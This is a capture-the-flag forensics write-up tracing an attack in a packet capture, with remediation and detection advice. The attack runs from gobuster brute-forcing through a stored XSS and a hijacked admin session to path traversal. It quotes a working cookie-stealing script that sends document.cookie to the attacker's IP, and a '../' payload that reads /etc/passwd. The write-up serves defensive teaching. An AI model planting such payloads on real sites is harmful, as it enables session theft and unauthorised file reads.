---
title: "RetailBreach"
date: 2026-12-19 18:00:00 +0200
categories: [Writeups, CyberDefenders]
tags: [network-forensics, wireshark, gobuster, xss, session-hijacking, path-traversal]
description: Following an attacker through a packet capture, from directory brute-forcing to a stored XSS that stole an admin's session cookie, and a path traversal in the admin panel's log viewer.
image:
  path: /assets/img/retailbreach/00-cover.png
  alt: The attacker using the admin's session cookie, ending with the path traversal
---

In this CyberDefenders lab, ShopSphere, an online retail platform, saw admin logins late at night and complaints from customers about strange account activity. The evidence was a single packet capture taken at the web server. It shows an attacker brute-forcing directories, planting a stored XSS payload in the reviews page, taking over the admin's session with the stolen cookie, and reading a system file through the admin panel's log viewer. All timestamps are in UTC.

## Summary

### Hosts

| IP              | Description                                          |
| --------------- | ---------------------------------------------------- |
| 111.224.180.128 | Attacker                                             |
| 135.143.142.5   | Admin's workstation                                  |
| 73.124.17.52    | Web server, `shopsphere.com` (Apache 2.4.52, Ubuntu) |

### Attacker artifacts

| Item                   | Value                                 |
| ---------------------- | ------------------------------------- |
| Brute-forcing tool     | gobuster 3.6                          |
| XSS location           | `/reviews.php`                        |
| Stolen session cookie  | `PHPSESSID=lqkctf24s9h9lg67teu8uevn3q` |
| Exploited script       | `/admin/log_viewer.php`               |
| Path traversal payload | `../../../../../etc/passwd`           |

### Timeline

| Time (2024-03-29) | Event                                                   |
| ----------------- | ------------------------------------------------------- |
| 11:52:53          | First traffic from the attacker                         |
| 12:01:40          | Directory brute-forcing with gobuster                   |
| 12:08:47          | XSS payload posted to `/reviews.php`                    |
| 12:09:50          | Admin opens `/reviews.php` and loads the payload        |
| 12:11:02          | Attacker starts using the admin's session cookie        |
| 12:11:45          | Attacker opens `/admin/log_viewer.php`                  |
| 12:12:12          | Attacker requests `/etc/passwd` through the log viewer  |

## 1. Finding the attacker

Wireshark's conversation statistics (Statistics > Conversations > IPv4) show only two addresses talking to the web server:

![IPv4 conversations in Wireshark](/assets/img/retailbreach/01-conversations.png)

The conversation with 111.224.180.128 has 14,517 packets over about 38 minutes, against 179 for 135.143.142.5. That's far more than one person browsing a shop, so I filtered on that address:

```
ip.addr == 111.224.180.128
```

### Key findings

- Attacker's IP address: 111.224.180.128

## 2. Directory brute-forcing

The attacker's traffic is a long run of GET requests for common directory names, several of them within the same millisecond, and most of them answered with `404 Not Found`:

![Brute-forcing requests from the attacker](/assets/img/retailbreach/02-gobuster-requests.png)

Following one of the streams shows that the attacker didn't change the tool's default User-Agent:

![gobuster User-Agent in the HTTP stream](/assets/img/retailbreach/03-gobuster-user-agent.png)

```http
GET /.perf HTTP/1.1
Host: shopsphere.com
User-Agent: gobuster/3.6
```

The responses also identify the web server as Apache 2.4.52 on Ubuntu.

### Key findings

- Directory brute-forcing tool: gobuster 3.6

## 3. Stored XSS in the reviews page

Filtering for the attacker's POST requests leaves only two packets, both to `/reviews.php`:

```
ip.src == 111.224.180.128 and http.request.method == "POST"
```

![The attacker's POST requests to /reviews.php](/assets/img/retailbreach/04-xss-post.png)

The second one, at 12:08:47, submitted this review:

```html
<script>fetch('http://111.224.180.128/' + document.cookie);</script>
```

> **What does the payload do?**  
> The review is saved and shown to everyone who opens the reviews page. When it loads, the browser runs the script, which sends a request to the attacker's server with the visitor's cookies in the URL. If the visitor is logged in as an admin, the attacker receives the admin's session cookie.
{: .prompt-info }

### Key findings

- XSS payload: `<script>fetch('http://111.224.180.128/' + document.cookie);</script>`

## 4. The admin loads the payload

The admin would open the page from their own machine, so I looked at the requests from the other address in the capture:

```
ip.src == 135.143.142.5 and http.request.method == "GET"
```

![Requests from the admin's workstation](/assets/img/retailbreach/05-admin-requests.png)

The admin visited `/reviews.php` twice. The first visit, at 11:50:53, was before the payload was posted. The second request came after it, and following its stream shows the script rendered into the page as-is, without escaping:

![The reviews page with the injected script, as the admin received it](/assets/img/retailbreach/06-admin-views-payload.png)

The page lists two reviews, "A great shop!" and the attacker's script, which matches the attacker's two POST requests. The admin's request carries their session cookie:

```http
Cookie: PHPSESSID=lqkctf24s9h9lg67teu8uevn3q
```

The frame details give the time of the request, 2024-03-29 12:09:50:

![Arrival time of the admin's request](/assets/img/retailbreach/07-admin-visit-time.png)

The capture was taken at the web server, so it doesn't include the request from the admin's browser to the attacker's server. What it does show is the attacker using the cookie shortly after (section 5). For the script to read the cookie, it can't have had the `HttpOnly` flag.

### Key findings

- First time the admin opened the page with the payload: 2024-03-29 12:09:50 UTC
- Stolen session token: `lqkctf24s9h9lg67teu8uevn3q`

## 5. Using the admin's session

To see what the attacker did with the cookie, I filtered for the attacker's requests that contain it:

```
ip.src == 111.224.180.128 and http contains "lqkctf24s9h9lg67teu8uevn3q"
```

![The attacker's requests with the admin's session cookie](/assets/img/retailbreach/08-attacker-cookie-reuse.png)

From 12:11:02 the attacker browsed the site as the admin, without logging in: the admin dashboard, `/admin/review_manager.php` and `/admin/log_viewer.php`.

## 6. Path traversal in the log viewer

The log viewer takes the file to show in its `file` parameter. The admin had used it earlier in the capture with `?file=error.log`, and the attacker made the same request at 12:11:51. At 12:12:12 the attacker replaced the file name with a path that climbs out of the log folder:

```http
GET /admin/log_viewer.php?file=../../../../../etc/passwd HTTP/1.1
```

Each `../` moves up one directory, so the script reads `/etc/passwd` instead of a log file. The script doesn't check that the requested file stays inside the log folder.

### Key findings

- Exploited script: `log_viewer.php`
- Payload used to read a system file: `../../../../../etc/passwd`

## 7. MITRE ATT&CK mapping

| Tactic            | Technique                               | Evidence             |
| ----------------- | --------------------------------------- | -------------------- |
| Reconnaissance    | T1595.003 Wordlist Scanning             | gobuster             |
| Credential Access | T1539 Steal Web Session Cookie          | XSS in `reviews.php` |
| Defense Evasion   | T1550.004 Web Session Cookie            | Admin's `PHPSESSID`  |
| Initial Access    | T1190 Exploit Public-Facing Application | `log_viewer.php`     |
| Collection        | T1005 Data from Local System            | `/etc/passwd`        |

## 8. Remediation

### Containment

- Block 111.224.180.128.
- End every active admin session, including `lqkctf24s9h9lg67teu8uevn3q`, and change the admin passwords.
- Delete the malicious review from the reviews database.

### Investigation

- Check what the attacker changed through `/admin/review_manager.php` and anything else they reached as the admin.
- Find out which other files the attacker read through the log viewer, and rotate any secrets those files contained.
- Check the accounts of customers who complained. Any logged-in user who opened the reviews page after 12:08:47 sent their cookie to the attacker too.

### Fixing the vulnerabilities

- Encode user input when it's shown on a page (for example, `htmlspecialchars()` in PHP), so a review is shown as text instead of running as a script.
- Set the `HttpOnly` flag on the session cookie so scripts can't read it, and add a Content Security Policy that blocks inline scripts and requests to unknown domains.
- Change the log viewer to accept only names from a fixed list of log files, never a path from the user.
- Expire admin sessions after a short idle time, and bind them to the client's IP address so a stolen cookie doesn't work from another machine.
- Restrict `/admin/` to the company network or a VPN.

### Detection

These match the exact patterns from this attack, so normal use of the site shouldn't trigger them:

- A request with the User-Agent `gobuster`.
- A review submitted to `/reviews.php` that contains `<script`.
- A request to `/admin/log_viewer.php` whose `file` parameter contains `../`.
- The same admin `PHPSESSID` used from two different IP addresses.
